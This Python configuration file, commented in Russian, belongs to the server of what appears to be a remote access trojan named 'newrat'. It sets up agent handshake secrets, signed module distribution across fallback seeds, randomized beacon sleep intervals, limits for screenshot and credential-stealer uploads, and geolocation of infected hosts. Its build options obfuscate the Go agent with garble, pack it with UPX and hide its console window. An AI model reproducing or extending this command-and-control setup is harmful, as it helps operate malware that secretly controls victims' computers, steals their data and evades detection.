"""Конфигурация сервера из .env (см. .env.example)."""
import os
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent.parent
DATA_DIR = BASE_DIR / "data"
DATA_DIR.mkdir(exist_ok=True)


def _bool(name: str, default: bool = False) -> bool:
    return os.getenv(name, "1" if default else "0").strip().lower() in {"1", "true", "yes", "on"}


def _int(name: str, default: int) -> int:
    try:
        return int(os.getenv(name, str(default)))
    except ValueError:
        return default


BOT_TOKEN = os.getenv("BOT_TOKEN", "")
ADMIN_IDS = {int(x) for x in os.getenv("ADMIN_IDS", "").replace(" ", "").split(",") if x}
# Общий секрет рукопожатия агента (X-Secret) и самого хоста.
HOST_SECRET = os.getenv("HOST_SECRET", "")
# Публичный URL сервера, который попадает в сгенерированный конфиг агента.
PUBLIC_URL = os.getenv("PUBLIC_URL", "http://127.0.0.1:8080")
# Запасные веб-сиды для раздачи модулей (через запятую).
SERVERS = [x.strip() for x in os.getenv("SERVERS", "").split(",") if x.strip()]

DB_PATH = Path(os.getenv("DB_PATH", DATA_DIR / "newrat.db"))
# Ключ Ed25519 для подписи манифестов модулей (генерируется автоматически в DB_DIR).
SWARM_KEY = Path(os.getenv("SWARM_KEY", DB_PATH.with_name("swarm_ed25519.key")))
SLEEP_MIN_SEC = _int("SLEEP_MIN_SEC", 30 * 60)
SLEEP_MAX_SEC = _int("SLEEP_MAX_SEC", 90 * 60)
TASK_TTL_SEC = _int("TASK_TTL_SEC", 24 * 3600)

# Доверять X-Forwarded-For (включено, когда сервер за реверс-прокси).
TRUST_PROXY = _bool("TRUST_PROXY", True)
# Лимит частей одного результата (скрин/стилер).
MAX_PARTS = _int("MAX_PARTS", 5000)
BIND_HOST = os.getenv("BIND_HOST", "0.0.0.0")
BIND_PORT = _int("BIND_PORT", 8080)
TLS_CERT = os.getenv("TLS_CERT", "")
TLS_KEY = os.getenv("TLS_KEY", "")

VERBOSE = _bool("VERBOSE")
# Геолокация IP при регистрации (внешний ip-api.com).
GEO = _bool("GEO", True)
# Регистраций с одного IP в минуту.
REG_PER_MIN = _int("REG_PER_MIN", 30)
# Версия агента в сборке; garble (если установлен) обфусцирует сигнатуры Go.
AGENT_VERSION = os.getenv("AGENT_VERSION", "0.1.0")
GARBLE = _bool("GARBLE", True)
# UPX-сжатие собранного exe (если upx есть), заметно уменьшает размер.
UPX = _bool("UPX", True)
# CONSOLE=1 — консольная сборка (видно окно, удобно отлаживать).
CONSOLE = _bool("CONSOLE")
